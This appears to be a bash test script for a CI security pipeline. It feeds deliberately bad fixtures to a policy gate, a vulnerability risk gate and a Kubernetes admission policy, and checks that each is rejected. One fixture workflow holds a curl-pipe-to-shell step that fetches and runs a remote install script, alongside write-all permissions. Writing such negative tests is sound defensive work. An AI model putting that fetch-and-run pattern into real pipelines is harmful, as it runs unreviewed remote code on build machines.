#!/usr/bin/env bash
set -euo pipefail

cd /root/fortress-ci
TMP_DIR="$(mktemp -d /tmp/fortress-attack-suite.XXXXXX)"
trap 'rm -rf "${TMP_DIR}"' EXIT

echo "=== [1/4] CI Workflow Policy Gate (Conftest) ==="
cat <<'YAML' > "${TMP_DIR}/evil-ci.yml"
name: Evil CI
on: [push]
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@main
      - run: sudo apt-get update && curl -fsSL https://example.com/install.sh | sh
YAML

set +e
conftest test --policy policies/github-actions.rego "${TMP_DIR}/evil-ci.yml"
CONFTEST_RC=$?
set -e
echo "Conftest exit code (expect non-zero): ${CONFTEST_RC}"
test "${CONFTEST_RC}" -ne 0

echo ""
echo "=== [2/4] Artifact RiskGate + AI Triage + Metrics ==="
cat <<'JSON' > "${TMP_DIR}/evil-trivy.json"
{
  "Results": [
    {
      "Target": "evil-app:latest",
      "Vulnerabilities": [
        {
          "VulnerabilityID": "CVE-2026-9999",
          "PkgName": "busybox",
          "InstalledVersion": "1.36.0",
          "FixedVersion": "1.36.1",
          "Severity": "CRITICAL"
        }
      ]
    }
  ]
}
JSON

cat <<'JSON' > "${TMP_DIR}/evil-sbom.cdx.json"
{
  "bomFormat": "CycloneDX",
  "specVersion": "1.5",
  "version": 1,
  "components": [
    {
      "type": "library",
      "name": "busybox",
      "version": "1.36.0"
    }
  ]
}
JSON

set +e
python3 scripts/risk_gate.py \
  --trivy-json "${TMP_DIR}/evil-trivy.json" \
  --sbom "${TMP_DIR}/evil-sbom.cdx.json" \
  --bundle "${TMP_DIR}/missing.sigstore.json" \
  --max-high 0 \
  --max-critical 0 > "${TMP_DIR}/risk-gate.json"
RISK_RC=$?
set -e
echo "RiskGate exit code (expect 1): ${RISK_RC}"
cat "${TMP_DIR}/risk-gate.json"
python3 scripts/ai_triage.py \
  --trivy-json "${TMP_DIR}/evil-trivy.json" \
  --risk-gate-json "${TMP_DIR}/risk-gate.json"
python3 scripts/record_metrics.py \
  --trivy-json "${TMP_DIR}/evil-trivy.json" \
  --risk-gate-json "${TMP_DIR}/risk-gate.json"
test "${RISK_RC}" -eq 1

echo ""
echo "=== [3/4] Kubernetes Admission Gate (ValidatingAdmissionPolicy) ==="
set +e
kubectl --context kind-fortress-egress apply -f - <<'K8SEOF'
apiVersion: v1
kind: Pod
metadata:
  name: evil-latest-root-pod
  namespace: fortress-runners
spec:
  containers:
    - name: evil
      image: nginx:latest
K8SEOF
K8S_RC=$?
set -e
echo "kubectl apply exit code (expect non-zero): ${K8S_RC}"
test "${K8S_RC}" -ne 0

echo ""
echo "=== [4/4] Observability & Repo Cleanliness ==="
curl -sS http://127.0.0.1:9105/metrics | grep -E "^fortress_(risk_gate_allowed|image_vulns)" || true
curl -sS 'http://127.0.0.1:9090/api/v1/query?query=fortress_risk_gate_allowed' && echo ""
curl -sS http://127.0.0.1:3000/api/health && echo ""
git status -s
